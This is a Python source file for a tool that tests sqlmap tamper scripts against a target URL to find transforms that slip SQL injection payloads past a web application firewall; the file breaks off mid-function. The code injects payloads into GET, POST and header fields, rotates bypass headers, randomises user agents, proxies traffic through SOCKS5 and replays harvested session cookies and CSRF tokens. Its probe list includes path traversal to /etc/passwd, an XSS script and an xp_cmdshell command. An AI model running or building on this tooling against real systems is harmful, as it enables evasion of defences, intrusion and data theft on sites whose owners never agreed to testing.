#!/usr/bin/env python3
"""
Tamper — Quick SQLMap Tamper Suggester

Test SQLMap tamper scripts against a target to find WAF/IDS/IPS bypasses.
"""

import argparse
import hashlib
import importlib.util
import itertools
import json as _json
import math
import os
import random as _random
import re
import socket
import ssl
import sys
import tempfile
import threading
import time
from collections import Counter
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from pathlib import Path
from urllib.parse import quote, urlsplit
from urllib.request import (
    HTTPError,
    HTTPHandler,
    HTTPRedirectHandler,
    HTTPSHandler,
    ProxyHandler,
    Request as URLRequest,
    build_opener,
)

DEFAULT_AGENT = "Mozilla/5.0 (compatible; Tamper/2.0)"
_ERROR_COUNTS = Counter()
_RATE_LIMIT_CODES = (429, 503)

# ---------------------------------------------------------------------------
# ANSI colour codes
# ---------------------------------------------------------------------------
C = {
    "R1": "\033[1;31m", "R0": "\033[0;31m",
    "G1": "\033[1;32m", "G0": "\033[0;32m",
    "Y1": "\033[1;33m", "Y0": "\033[0;33m",
    "B1": "\033[1;34m", "B0": "\033[0;34m",
    "C1": "\033[1;35m", "C0": "\033[0;35m",
    "W1": "\033[1;38m", "W0": "\033[0;38m",
    "E":  "\033[0m",
}

# ---------------------------------------------------------------------------
# Logging helpers
# ---------------------------------------------------------------------------

def _ts():
    return time.strftime("%H:%M:%S")


def _log(tag, c_tag, c_msg, msg, code=None):
    line = f"[{C['C1']}{_ts()}{C['E']}] [{c_tag}{tag}{C['E']}] {c_msg}{msg}{C['E']}"
    # Progress is rendered on stderr with a carriage return.  Serialize log
    # output with the progress redraw so concurrent workers cannot overwrite
    # completed tamper messages in an interactive terminal.
    with _prog_lock:
        if _prog_active:
            sys.stderr.write("\r" + " " * len(_prog_line) + "\r")
        print(line, flush=True)
        if _prog_active:
            sys.stderr.write(_prog_line)
            sys.stderr.flush()
    if code is not None:
        sys.exit(code)


def info(msg, code=None):    _log("INFO",   C["G0"], C["G1"], msg, code)
def info2(msg, code=None):   _log("INFO",   C["G1"], C["G0"], msg, code)
def info_y(msg, code=None):  _log("INFO",   C["Y0"], C["Y1"], msg, code)
def info2_y(msg, code=None): _log("INFO",   C["Y1"], C["Y0"], msg, code)
def warn(msg, code=None):    _log("WARN",   C["R0"], C["R1"], msg, code)
def warn2(msg, code=None):   _log("WARN",   C["R1"], C["Y0"], msg, code)
def payload_msg(msg):        _log("PAYLOAD", C["B1"], C["W1"], msg)
def result_msg(msg):         _log("RESULT",  C["G1"], C["W1"], msg)


# ---------------------------------------------------------------------------
# Banner
# ---------------------------------------------------------------------------

BANNER = r"""
 ___________  ___ _____  ___   ________  
/_  __/ __  |/ _ / __  \/ _ \ /  ___/ _ \ 
 / / / /_/ // __/ / /_/ / __//  /__ / , _/
/_/  \__,_/ \__/_/ /_/\___/\___//_/|_| 
                                             
 SQLMap Tamper Suggester
         Mod by KingP
-----------------------------------"""


def banner(blank=False):
    print(BANNER)
    if blank:
        print()


# ---------------------------------------------------------------------------
# Random user-agent
# ---------------------------------------------------------------------------

_UA_PATH = Path(__file__).resolve().parent / "db" / "user_agents.txt"


def random_agent():
    if _UA_PATH.exists():
        with open(_UA_PATH, "rb") as fh:
            agents = [line.strip() for line in fh]
        if agents:
            val = _random.choice(agents)
            return val.decode() if isinstance(val, bytes) else val
    return DEFAULT_AGENT


# ---------------------------------------------------------------------------
# Payload loading
# ---------------------------------------------------------------------------

def load_payloads(arg):
    """Return a list of payload strings.

    If *arg* starts with ``@`` treat the remainder as a file path and
    load one payload per line (``#`` comments and blank lines are skipped).
    Otherwise return a single-element list.
    """
    if arg.startswith("@"):
        path = arg[1:]
        if not os.path.isfile(path):
            warn2(f"payload file not found: {path}", 1)
        with open(path) as fh:
            return [
                line.strip()
                for line in fh
                if line.strip() and not line.strip().startswith("#")
            ]
    return [arg]


# ---------------------------------------------------------------------------
# Parameter injection
# ---------------------------------------------------------------------------

class ParamsInjector:
    """Insert a payload into GET params, POST data, and headers."""

    def __init__(self, url, payload, data=None, headers=None):
        self.url = url
        self.payload = payload
        self.data = data or ""
        self.headers = dict(headers) if headers else {}

    def _encoded_payload(self):
        """Make a tampered value safe to place in a URL or form body.

        Tamper scripts commonly return raw spaces, quotes, or ampersands.  Those
        are valid payload characters but cannot be inserted directly into a URL
        (and ampersands would otherwise create new form parameters).  Preserve
        existing percent escapes so SQLMap-style encoded payloads are not
        double-encoded.
        """
        return quote(str(self.payload), safe="%")

    def _substitute(self, text):
        """Replace an explicit injection marker with the payload.

        Supports both ``%%...%%`` (legacy) and ``*`` (SQLMap-style) markers.
        Returns the substituted text, or None if no marker is present.
        """
        if re.search(r"%%.*?%%", text, re.I):
            return re.sub(r"%%.*?%%", self._encoded_payload(), text)
        if "*" in text:
            return text.replace("*", self._encoded_payload())
        return None

    def inject(self):
        result = {"get": [], "post": [], "headers": {}, "h_injected": False,
                  "get_labels": [], "post_labels": [], "header_labels": []}
        self._inject_get(result)
        self._inject_post(result)
        self._inject_headers(result)
        return result

    def _inject_get(self, result):
        u = self.url
        sub = self._substitute(u)
        if sub is not None:
            result["get"].append(sub)
            result["get_labels"].append("URL")
        elif "?" in u and "=" in u:
            base, qs = u.split("?", 1)
            payload = self._encoded_payload()
            for param in qs.split("&"):
                if "=" not in param:
                    continue
                key, _ = param.split("=", 1)
                result["get"].append(f"{base}?{key}={payload}")
                result["get_labels"].append(f"GET:{key}")

    def _inject_post(self, result):
        d = self.data
        sub = self._substitute(d)
        if sub is not None:
            result["post"].append(sub)
            result["post_labels"].append("POST")
        elif "=" in d:
            payload = self._encoded_payload()
            for param in d.split("&"):
                if "=" not in param:
                    continue
                key, _ = param.split("=", 1)
                result["post"].append(f"{key}={payload}")
                result["post_labels"].append(f"POST:{key}")

    def _inject_headers(self, result):
        for name, value in list(self.headers.items()):
            if re.search(r"%%", name, re.I) or re.search(r"%%", value, re.I) \
                    or "*" in name or "*" in value:
                result["h_injected"] = True
                sub = re.sub(r"%%.*?%%", self.payload, value).replace("*", self.payload)
                self.headers[name] = sub
                result["header_labels"].append(name)
        result["headers"].update(self.headers)


# ---------------------------------------------------------------------------
# HTTP client
# ---------------------------------------------------------------------------

class NoRedirectHandler(HTTPRedirectHandler):
    def http_error_302(self, req, fp, code, msg, hdrs):
        return fp

    http_error_301 = http_error_302
    http_error_303 = http_error_302
    http_error_307 = http_error_302


class HTTPResponse:
    def __init__(self, resp):
        self.url = resp.geturl()
        self.code = resp.getcode()
        self.content = resp.read()
        self.content_length = len(self.content)
        self.headers = {}
        self.set_cookies = []
        for h in resp.getheaders():
            name = h[0].lower()
            if name == "set-cookie":
                self.set_cookies.append(h[1])
            self.headers[name] = h[1]

    @property
    def text(self):
        return self.content.decode("utf-8", errors="ignore")


class Requester:
    def __init__(self, agent, cookie, proxy, socks5, timeout, delay,
                 allow_redirect, verify_ssl=False, extra_headers=None,
                 rotate_headers=None, session=False, fetch_tokens=False):
        self.agent = agent or DEFAULT_AGENT
        self.cookie = cookie
        self.proxy = proxy
        self.timeout = timeout
        self.delay = delay
        self.allow_redirect = allow_redirect
        self.extra_headers = extra_headers or {}
        self.rotate_headers = dict(rotate_headers or {})
        self._rotate_keys = list(self.rotate_headers.keys())
        self._rotate_idx = 0
        self._rotate_lock = threading.Lock()
        self._delay_lock = threading.Lock()
        self.session = session
        self.fetch_tokens = fetch_tokens
        self.cookies = {}
        if cookie:
            for part in cookie.split(";"):
                if "=" in part:
                    k, v = part.strip().split("=", 1)
                    self.cookies[k] = v
        self.tokens = {}
        self._jar_lock = threading.Lock()
        self._rate_limit_streak = 0
        self._auth_error_streak = 0
        self._streak_lock = threading.Lock()
        self._opener = None
        if socks5:
            self._setup_socks5(socks5)
        self._build_opener(verify_ssl)

    def _setup_socks5(self, addr):
        try:
            import socks
        except ImportError:
            warn2("SOCKS5 support requires PySocks:  pip install PySocks")
            sys.exit(1)
        host, _, port = addr.partition(":")
        socks.set_default_proxy(socks.SOCKS5, host, int(port or "9050"))
        socket.socket = socks.socksocket

    def _build_opener(self, verify_ssl):
        ctx = ssl.create_default_context()
        if not verify_ssl:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE

        handlers = [HTTPHandler(), HTTPSHandler(context=ctx)]
        if not self.allow_redirect:
            handlers.append(NoRedirectHandler())
        if self.proxy:
            handlers.append(ProxyHandler({"http": self.proxy, "https": self.proxy}))

        if self.timeout:
            socket.setdefaulttimeout(float(self.timeout))

        self._opener = build_opener(*handlers)

    def send(self, url, method="GET", data=None, headers=None, retries=2, rotate=None):
        if self.delay > 0:
            with self._delay_lock:
                time.sleep(self.delay)

        hdrs = {"User-Agent": self.agent}
        hdrs.update(self.extra_headers)
        used = None
        if rotate is not None and rotate in self.rotate_headers and rotate not in hdrs:
            hdrs[rotate] = self.rotate_headers[rotate]
            used = rotate
        elif self._rotate_keys:
            with self._rotate_lock:
                name = self._rotate_keys[self._rotate_idx % len(self._rotate_keys)]
                self._rotate_idx += 1
            if name not in hdrs:
                hdrs[name] = self.rotate_headers[name]
                used = name
        if self.fetch_tokens:
            for name, value in self.tokens.items():
                hdrs.setdefault(_token_header_name(name), value)
        hdrs.update(headers or {})
        if self.cookies:
            hdrs["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())

        method = method.upper()
        if method == "GET":
            if data:
                sep = "&" if "?" in url else "?"
                url = f"{url}{sep}{data}"
                data = None
        elif method == "POST":
            if isinstance(data, str):
                if self.fetch_tokens and self.tokens:
                    data = _inject_token_params(data, self.tokens)
                data = data.encode("utf-8")
        else:
            data = None

        for attempt in range(retries + 1):
            req = URLRequest(url, data=data, headers=hdrs)
            try:
                resp = self._opener.open(req)
                resp = HTTPResponse(resp)
            except HTTPError as e:
                resp = HTTPResponse(e)
            except (socket.timeout, OSError, ConnectionError) as e:
                if attempt < retries:
                    time.sleep(1.0 * (attempt + 1))
                    continue
                raise
            if resp.code in _RATE_LIMIT_CODES and attempt < retries:
                _record_error("rate limited")
                backoff = min(2 ** attempt, 8.0)
                warn2(f"rate limited ({resp.code}) — backing off {backoff:.1f}s, "
                      f"retry {attempt + 1}/{retries}")
                time.sleep(backoff)
                continue
            resp.waf_header = used
            with self._streak_lock:
                if resp.code in _RATE_LIMIT_CODES:
                    self._rate_limit_streak += 1
                else:
                    self._rate_limit_streak = 0
                if (self.session or self.fetch_tokens) and resp.code == 401:
                    self._auth_error_streak += 1
                else:
                    self._auth_error_streak = 0
            self._harvest(resp)
            return resp

    def rate_limited(self, threshold=5):
        """True after *threshold* consecutive throttled responses (429/503)."""
        with self._streak_lock:
            return self._rate_limit_streak >= threshold

    def auth_stale(self, threshold=3):
        """True after *threshold* consecutive 401 responses (stale tokens)."""
        with self._streak_lock:
            return self._auth_error_streak >= threshold

    def reset_rate_limit(self):
        """Clear the rate-limit streak after a successful re-baseline."""
        with self._streak_lock:
            self._rate_limit_streak = 0

    def refresh_tokens(self):
        """Drop captured tokens so the next response re-captures them."""
        with self._jar_lock:
            self.tokens.clear()
        with self._streak_lock:
            self._auth_error_streak = 0

    def _harvest(self, resp):
        """Capture session cookies and auth tokens from a response."""
        with self._jar_lock:
            if self.session:
                for c in resp.set_cookies:
                    name, _, val = c.partition("=")
                    self.cookies[name.strip()] = val.split(";", 1)[0].strip()
            if self.fetch_tokens and resp.content:
                for name, value in extract_tokens(resp.text):
                    if value and name not in self.tokens:
                        self.tokens[name] = value


# ---------------------------------------------------------------------------
# Token / session helpers
# ---------------------------------------------------------------------------

_TOKEN_NAME_RE = re.compile(
    r"(?:csrf|_token|authenticity|cf_?token|access_token|sid|session|token)",
    re.I,
)

_TOKEN_HEADER_MAP = {
    "csrf": "X-CSRF-Token",
    "csrf_token": "X-CSRF-Token",
    "csrftoken": "X-CSRF-Token",
    "_token": "X-CSRF-Token",
    "csrf-token": "X-CSRF-Token",
    "authenticity_token": "X-CSRF-Token",
    "cf_token": "X-CF-Token",
    "access_token": "X-Access-Token",
    "sid": "X-SID",
    "session": "X-Session",
}

_META_NAME_RE = re.compile(
    r'<meta\b[^>]*\b(?:name|property)=["\']([^"\']+)["\'][^>]*\bcontent=["\']([^"\']+)["\']',
    re.I,
)
_META_REV_RE = re.compile(
    r'<meta\b[^>]*\bcontent=["\']([^"\']+)["\'][^>]*\b(?:name|property)=["\']([^"\']+)["\']',
    re.I,
)
_JS_TOKEN_RE = re.compile(
    r'["\']([^"\']*(?:csrf|token|authenticity)[^"\']*)["\']\s*[:=]\s*["\']([^"\']{6,})["\']',
    re.I,
)


def _html_attr(tag, attr):
    m = re.search(rf'\b{re.escape(attr)}\s*=\s*["\']?([^"\'>\s]+)', tag, re.I)
    return m.group(1) if m else None


def extract_tokens(text):
    """Scan an HTML/JS body for common auth/CSRF token name=value pairs."""
    tokens = {}
    if not text:
        return []

    for m in re.finditer(r"<input\b[^>]*>", text, re.I):
        tag = m.group(0)
        name = _html_attr(tag, "name")
        if not name or not _TOKEN_NAME_RE.search(name):
            continue
        value = _html_attr(tag, "value")
        if value:
            tokens[name] = value

    for m in _META_NAME_RE.finditer(text):
        if _TOKEN_NAME_RE.search(m.group(1)) and m.group(2):
            tokens[m.group(1)] = m.group(2)
    for m in _META_REV_RE.finditer(text):
        if _TOKEN_NAME_RE.search(m.group(2)) and m.group(1):
            tokens[m.group(2)] = m.group(1)

    for m in _JS_TOKEN_RE.finditer(text):
        if m.group(2):
            tokens[m.group(1)] = m.group(2)

    return list(tokens.items())


def _token_header_name(name):
    return _TOKEN_HEADER_MAP.get(name.strip().lower(), f"X-{name}")


def _inject_token_params(data, tokens):
    """Append fetched auth tokens to an existing form-encoded POST body.

    Existing fields are left untouched (their percent-encoding is preserved)
    so tampered payload values are never double-encoded.
    """
    existing = set()
    for pair in data.split("&"):
        if "=" in pair:
            existing.add(pair.split("=", 1)[0])
    parts = [data] if data else []
    for name, value in tokens.items():
        if name not in existing:
            parts.append(f"{name}={quote(str(value), safe='')}")
    return "&".join(parts)


# ---------------------------------------------------------------------------
# Tamper / WAF loaders
# ---------------------------------------------------------------------------

_HERE = Path(__file__).resolve().parent


def load_modules(folder, dbms_filter=None):
    results = []
    for f in sorted(Path(folder).glob("*.py")):
        if f.name == "__init__.py":
            continue
        try:
            spec = importlib.util.spec_from_file_location(f.stem, str(f))
            mod = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(mod)
            func = getattr(mod, f.stem, None)
            if callable(func):
                if not hasattr(func, "__tamper_priority__"):
                    func.__tamper_priority__ = getattr(mod, "__tamper_priority__", 0)
                if dbms_filter is None or dbms_filter == "all" or dbms_filter in func.__name__:
                    results.append(func)
        except Exception:
            _record_error("module load")
            continue
    return results


def load_tampers(dbms="all"):
    return load_modules(_HERE / "tamper", dbms)


def load_waf_detectors():
    return load_modules(_HERE / "waf", None)


# ---------------------------------------------------------------------------
# WAF detection
# ---------------------------------------------------------------------------

_WAF_CACHE = None


def detect_waf(headers, content, code):
    global _WAF_CACHE
    if _WAF_CACHE is None:
        _WAF_CACHE = load_waf_detectors()
    for func in _WAF_CACHE:
        try:
            result = func(headers, content, code)
            if result:
                info2(f"WAF/IPS/IDS identified as: {C['W1']}{result}{C['E']}")
                return True
        except Exception:
            _record_error("WAF detector")
            continue
    return False


# ---------------------------------------------------------------------------
# CLI argument parsing
# ---------------------------------------------------------------------------

def make_parser():
    p = argparse.ArgumentParser(
        prog="tamper",
        description="Tamper — Quick SQLMap Tamper Suggester",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("-u", "--url", help="Target URL (e.g. http://test.com/index.php?id=1)")
    p.add_argument("-p", "--payload", help="SQLMap payload (or @/path/to/payloads.txt)")
    p.add_argument("-d", "--dbms", default="general",
                   help="DBMS: mysql, mssql, postgresql, oracle, general")
    p.add_argument("-m", "--method", default="GET", choices=["GET", "POST"],
                   help="HTTP method (default: GET)")
    p.add_argument("-D", "--data", default="", help="POST data")
    p.add_argument("-C", "--concat", help='Concatenate tampers (e.g. "t1,t2,..")')
    p.add_argument("-H", "--headers", action="append",
                   help='Set request header (e.g. -H "X-Forwarded-For: 127.0.0.1")')
    p.add_argument("-a", "--agent", help="HTTP User-Agent")
    p.add_argument("-c", "--cookie", help="HTTP Cookie")
    p.add_argument("-r", "--random-agent", action="store_true", help="Use random User-Agent")
    p.add_argument("-A", "--allow-redirect", action="store_true", help="Allow redirects")
    p.add_argument("-t", "--timeout", type=float, help="Request timeout (seconds)")
    p.add_argument("-v", "--verbose", action="store_true", help="Verbose output")
    p.add_argument("-g", "--get-tampers", action="store_true", help="List available tampers")
    p.add_argument("--list-waf", action="store_true", help="List available WAF detectors")
    p.add_argument("--threads", type=int, default=5, help="Concurrent threads (default: 5)")
    p.add_argument("--proxy", help="HTTP proxy (e.g. http://127.0.0.1:8080)")
    p.add_argument("--socks5", help="SOCKS5 proxy (e.g. 127.0.0.1:9050)")
    p.add_argument("--delay", type=float, default=0.0,
                   help="Delay between requests in seconds (default: 0)")
    p.add_argument("--auto-combine", action="store_true", default=True,
                   help="Auto-combine tampers when no single tamper works")
    p.add_argument("--no-auto-combine", action="store_false", dest="auto_combine",
                   help="Disable auto-combination")
    p.add_argument("--max-depth", type=int, default=3,
                   help="Max tamper chain depth for auto-combine (default: 3)")
    p.add_argument("--verify-ssl", action="store_true", help=argparse.SUPPRESS)
    p.add_argument("--insecure", action="store_true",
                   help="Disable TLS certificate verification (not recommended)")
    p.add_argument("-o", "--output", help="Save found tampers to file (.json or .jsonl)")
    p.add_argument("--output-format", choices=["json", "jsonl"],
                   help="Output format (default: json for .json, jsonl otherwise)")
    p.add_argument("--success-regex", help="Regex that MUST match response body for success")
    p.add_argument("--failure-regex", help="Regex that MUST NOT match response body")
    p.add_argument("--waf-headers", action="store_true",
                   help="Rotate common WAF-bypass headers (X-Forwarded-For, etc.), one per request")
    p.add_argument("--waf-headers-all", action="store_true",
                   help="Test every tamper against every WAF-bypass header individually")
    p.add_argument("--session", action="store_true",
                   help="Maintain a cookie jar from Set-Cookie responses (PHPSESSID, SID, cf_token, ...) and replay it on every request")
    p.add_argument("--fetch-tokens", action="store_true",
                   help="Auto-detect CSRF/auth tokens in response bodies and replay them as headers and POST params")
    p.add_argument("--skip-known-combos", action="store_true",
                   help="Skip pre-defined tamper combinations, go straight to auto-combine")
    p.add_argument("--max-combinations", type=int, default=10000,
                   help="Maximum combinations tested per depth (default: 10000)")
    p.add_argument("--stop-on-first", action="store_true",
                   help="Stop testing as soon as the first bypass is found")
    p.add_argument("--dry-run", action="store_true",
                   help="Show generated requests without sending them")
    return p


def parse_headers(raw_list):
    headers = {}
    for h in (raw_list or []):
        if ":" not in h:
            warn2(f"malformed header, skipping: {h}")
            continue
        k, v = h.split(":", 1)
        headers[k.strip()] = v.strip()
    return headers


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _blocked(code):
    return code is not None and code in range(400, 599)


def _success(code):
    return code is not None and code in range(200, 299)


def _tamper_short_name(tamper_func):
    name = tamper_func.__name__
    parts = name.split("_", 1)
    return parts[1] if len(parts) > 1 else name


def _tamper_priority(tamper_func):
    return getattr(tamper_func, "__tamper_priority__", 0)


def _record_error(kind):
    """Record a recoverable error for the end-of-run diagnostic summary."""
    _ERROR_COUNTS[kind] += 1


def _print_error_summary():
    if not _ERROR_COUNTS:
        return
    info2("error summary:")
    for kind, count in _ERROR_COUNTS.most_common():
        info2(f"  {kind}: {count}")


def _response_fingerprint(resp):
    """Return stable response attributes used to reject unchanged results."""
    if not resp:
        return None
    digest = hashlib.sha256(resp.content).hexdigest()
    return (
        resp.code,
        resp.headers.get("content-type", "").split(";", 1)[0].lower(),
        resp.content_length,
        digest,
    )


def _is_success(resp, kwargs, baseline=None):
    """Apply status code + content checks to determine if a response is a bypass.

    A response is considered a successful bypass when:
      - status is 2xx
      - *failure_regex* (if set) does NOT match the body
      - *success_regex* (if set) DOES match the body
    """
    if not resp:
        return False
    if not _success(resp.code):
        return False
    if baseline is not None and _response_fingerprint(resp) == _response_fingerprint(baseline):
        return False
    text = resp.text
    if kwargs.get("failure_regex"):
        if re.search(kwargs["failure_regex"], text, re.I):
            return False
    if kwargs.get("success_regex"):
        if not re.search(kwargs["success_regex"], text, re.I):
            return False
    return True


def _diff_summary(baseline, resp):
    """Return a short human-readable diff between baseline and current response."""
    if baseline is None or resp is None:
        return ""
    parts = []
    if baseline.code != resp.code:
        parts.append(f"code {baseline.code}→{resp.code}")
    delta = resp.content_length - baseline.content_length
    if abs(delta) > 10:
        parts.append(f"size {delta:+d}")
    for hdr in ("server", "x-powered-by", "content-type"):
        if baseline.headers.get(hdr) != resp.headers.get(hdr):
            parts.append(f"{hdr} changed")
            break
    return ", ".join(parts) if parts else ""


# ---------------------------------------------------------------------------
# Progress bar
# ---------------------------------------------------------------------------

_prog_lock = threading.Lock()
_prog_count = 0
_prog_total = 0
_prog_active = False
_prog_line = ""


def _prog_start(total):
    global _prog_count, _prog_total, _prog_active, _prog_line
    _prog_count = 0
    _prog_total = total
    _prog_active = bool(total)
    _prog_line = ""


def _prog_tick(name=""):
    global _prog_count, _prog_line
    with _prog_lock:
        _prog_count += 1
        pct = (_prog_count / _prog_total * 100) if _prog_total else 0
        bar = "█" * int(pct / 5) + "░" * (20 - int(pct / 5))
        _prog_line = f"  [{_prog_count:>3}/{_prog_total}] {bar} {pct:5.1f}%  {name:<30}"
        sys.stderr.write("\r" + _prog_line)
        sys.stderr.flush()


def _prog_done():
    global _prog_active, _prog_line
    with _prog_lock:
        sys.stderr.write("\r" + " " * len(_prog_line) + "\r")
        sys.stderr.flush()
        _prog_active = False
        _prog_line = ""


# ---------------------------------------------------------------------------
# Request helpers
# ---------------------------------------------------------------------------

def _send_all(kwargs, requester, injected, data_override=None, url_override=None,
              rotate=None):
    """Try every available injection point and return ALL HTTPResponses.

    GET params → GET request.  POST data → POST request.  Headers → original method.
    Returns list of HTTPResponse (may be empty).
    """
    url = url_override or kwargs["url"]
    data = data_override or kwargs["data"]
    method = kwargs["method"]
    headers = injected.get("headers", {})
    results = []

    for get_url, label in zip(
        injected.get("get", []), injected.get("get_labels", [])
    ):
        try:
            resp = requester.send(get_url, "GET", None, headers, rotate=rotate)
            resp.inject_point = label
            results.append(resp)
        except Exception as e:
            _record_error("GET request")
            warn(f"Request failed (GET): {e}")

    for post_data, label in zip(
        injected.get("post", []), injected.get("post_labels", [])
    ):
        try:
            resp = requester.send(url, "POST", post_data, headers, rotate=rotate)
            resp.inject_point = label
            results.append(resp)
        except Exception as e:
            _record_error("POST request")
            warn(f"Request failed (POST): {e}")

    if injected.get("h_injected"):
        labels = injected.get("header_labels", [])
        tag = f"header:{labels[0]}" if labels else "header"
        try:
            resp = requester.send(url, method, data, headers, rotate=rotate)
            resp.inject_point = tag
            results.append(resp)
        except Exception as e:
            _record_error("header request")
            warn(f"Request failed (HEADER): {e}")

    return results


def _send_first(kwargs, requester, injector, injected):
    """Send the first injected request and return its status code (int)."""
    results = _send_all(kwargs, requester, injected)
    return results[0].code if results else 200


def test_payload(kwargs, requester):
    """Send the payload and return the HTTP status code."""
    inj = ParamsInjector(kwargs["url"], kwargs["payload"], kwargs["data"], kwargs.get("headers"))
    return _send_first(kwargs, requester, inj, inj.inject())


# ---------------------------------------------------------------------------
# WAF probing
# ---------------------------------------------------------------------------

def _probe_waf(kwargs, requester):
    payloads = [
        "../etc/passwd",
        '" AND 1=2, OR 1=2',
        "<script>alert(1)</script>",
        "7116 AND 1=1 UNION ALL SELECT 1,NULL,<script>alert(\"XSS\")</script>,table_name "
        "FROM information_schema.tables WHERE 2>1--/**/;EXEC xp_cmdshell('cat ../../../etc/passwd')",
    ]
    for pl in payloads:
        p = pl.replace(" ", "%20")
        inj = ParamsInjector(kwargs["url"], p, kwargs["data"], kwargs.get("headers"))
        injected = inj.inject()
        try:
            for resp in _send_all(kwargs, requester, injected):
                if resp and detect_waf(resp.headers, resp.text, resp.code):
                    return
        except Exception:
            continue


# ---------------------------------------------------------------------------
# Baseline warmup
# ---------------------------------------------------------------------------

def _session_warmup(requester, url):
    """Fetch the target once to establish cookies/auth tokens before testing."""
    info2("establishing session (fetching cookies/auth tokens)...")
    try:
        resp = requester.send(url, "GET")
    except Exception as e:
        warn(f"session warmup failed: {e}")
        return
    if resp is None:
        warn("session warmup produced no response")
        return
    info2(f"session warmup: code={resp.code}  cookies={len(requester.cookies)}  "
          f"tokens={len(requester.tokens)}")


def _baseline_warmup(kwargs, requester):
    """Send a clean request (no payload) to establish the baseline response.

    Returns an HTTPResponse for later comparison, or None on failure.
    """
    info2("sending baseline request to establish normal response...")
    try:
        inj = ParamsInjector(kwargs["url"], "1", kwargs["data"], kwargs.get("headers"))
        injected = inj.inject()
        results = _send_all(kwargs, requester, injected)
    except Exception as e:
        warn(f"baseline request failed: {e}")
        return None

    resp = results[0] if results else None

    if resp is None:
        warn("baseline request produced no response")
        return None

    info2(f"baseline: code={resp.code}  size={resp.content_length}  "
          f"type={resp.headers.get('content-type', '?')[:40]}")
    if _blocked(resp.code):
        warn2(f"baseline returned {resp.code} — target may be unreachable")
    return resp


def _refresh_baseline_if_needed(kwargs, requester, baseline):
    """Re-fetch the baseline when the target starts rate-limiting us."""
    if baseline is None or not requester.rate_limited():
        return baseline
    info2("target rate-limited — refreshing baseline...")
    fresh = _baseline_warmup(kwargs, requester)
    if fresh is not None and not _blocked(fresh.code):
        info2(f"baseline refreshed: code={fresh.code}")
        requester.reset_rate_limit()
        return fresh
    warn2("still rate-limited — keeping current baseline")
    return baseline


def _refresh_session_if_stale(kwargs, requester):
    """Re-establish cookies/tokens after repeated 401 responses."""
    if not (requester.session or requester.fetch_tokens):
        return
    if not requester.auth_stale():
        return
    info2("auth tokens appear stale (repeated 401) — refreshing session...")
    requester.refresh_tokens()
    _session_warmup(requester, kwargs["url"])


# ---------------------------------------------------------------------------
# Single tamper testing
# ---------------------------------------------------------------------------

def _try_tamper(tamper_func, original_payload, url, method, data, headers,
                requester, kwargs, baseline, rotate=None, modified=None):
    """Apply one tamper and test the result.

    Returns (tamper_name, http_code, tamper_func, resp).
    *modified* may be passed in to skip re-computing the transform.
    """
    short = _tamper_short_name(tamper_func)

    if modified is None:
        try:
            modified = str(tamper_func(original_payload)).replace("\\u", "\\\\u")
        except Exception:
            return short, None, None, None

    if modified == original_payload:
        return short, None, None, None

    inj = ParamsInjector(url, modified, data, headers)
    injected = inj.inject()

    try:
        results = _send_all(kwargs, requester, injected, data_override=data,
                         url_override=url, rotate=rotate)
        _prog_tick(short)
        resp = None
        for r in results:
            if _is_success(r, kwargs, baseline):
                resp = r
                break
        if resp is None:
            resp = results[0] if results else None
        return short, resp.code if resp else None, tamper_func, resp
    except Exception:
        _record_error("tamper transform")
        _prog_tick(short)
        return short, None, None, None


# ---------------------------------------------------------------------------
# Parallel tamper runner
# ---------------------------------------------------------------------------

def _run_tampers_parallel(kwargs, requester, tampers, baseline, sweep_headers=None,
                          stop_on_first=False):
    """Test every tamper concurrently against the target.

    With sweep_headers, every tamper is tested once per WAF-bypass header.
    With stop_on_first, the scan halts as soon as the first bypass is found.
    Tampers that leave the payload unchanged, or duplicate another tamper's
    output, are pruned before testing.

    Returns (found_names, effective_funcs, found_details, best_header).
    found_details maps tamper name -> {"injection": label, "header": waf_header}.
    best_header is the WAF-bypass header that produced the most near-miss
    (2xx/3xx) responses, or None.
    """
    # Pre-compute transforms once, pruning no-op and duplicate outputs
    candidates = []
    seen_outputs = set()
    for t in sorted(tampers, key=_tamper_priority, reverse=True):
        try:
            modified = str(t(kwargs["payload"])).replace("\\u", "\\\\u")
        except Exception:
            _record_error("tamper transform")
            continue
        if modified == kwargs["payload"] or modified in seen_outputs:
            continue
        seen_outputs.add(modified)
        candidates.append((t, modified))

    total = len(candidates) * (len(sweep_headers) if sweep_headers else 1)
    found = []
    found_details = {}
    effective = []
    header_scores = Counter()
    best_header = None

    _prog_start(total)

    combos = (((t, h, m) for (t, m), h in itertools.product(candidates, sweep_headers))
              if sweep_headers else ((t, None, m) for t, m in candidates))

    pool = ThreadPoolExecutor(max_workers=kwargs.get("threads", 5))
    pending = {}
    stop = False

    def _submit_next():
        nonlocal stop
        if stop:
            return False
        try:
            t, h, m = next(combos)
        except StopIteration:
            return False
        pending[pool.submit(
            _try_tamper, t, kwargs["payload"], kwargs["url"],
            kwargs["method"], kwargs["data"], kwargs.get("headers"),
            requester, kwargs, baseline, rotate=h, modified=m,
        )] = (t, h)
        return True

    try:
        worker_limit = max(1, kwargs.get("threads", 5)) * 2
        for _ in range(min(worker_limit, total)):
            _submit_next()

        while pending and not stop:
            completed, _ = wait(tuple(pending), return_when=FIRST_COMPLETED)
            for future in completed:
                t, h = pending.pop(future)
                name = _tamper_short_name(t)
                _, code, func, resp = future.result()
                if func is not None and func not in effective:
                    effective.append(func)
                if code is None:
                    continue
                if _is_success(resp, kwargs, baseline):
                    diff = _diff_summary(baseline, resp)
                    hdr = getattr(resp, "waf_header", None)
                    ipt = getattr(resp, "inject_point", None)
                    itag = f" via {ipt}" if ipt else ""
                    tag = f" (header: {hdr})" if hdr else ""
                    info(f'return HTTP code "{code}", a potential tamper is found: '
                         f'"{name}"{itag}{tag}')
                    if diff and kwargs.get("verbose"):
                        info2(f"  diff: {diff}")
                    found.append(name)
                    found_details[name] = {"injection": ipt, "header": hdr}
                    if h:
                        header_scores[h] += 1
                    if stop_on_first:
                        stop = True
                        break
                elif _success(code) or code in range(300, 400):
                    if h:
                        header_scores[h] += 1
                elif _blocked(code):
                    if kwargs.get("verbose"):
                        diff = _diff_summary(baseline, resp)
                        extra = f"  diff: {diff}" if diff else ""
                        hdr = getattr(resp, "waf_header", None)
                        htag = f"  header: {hdr}" if hdr else ""
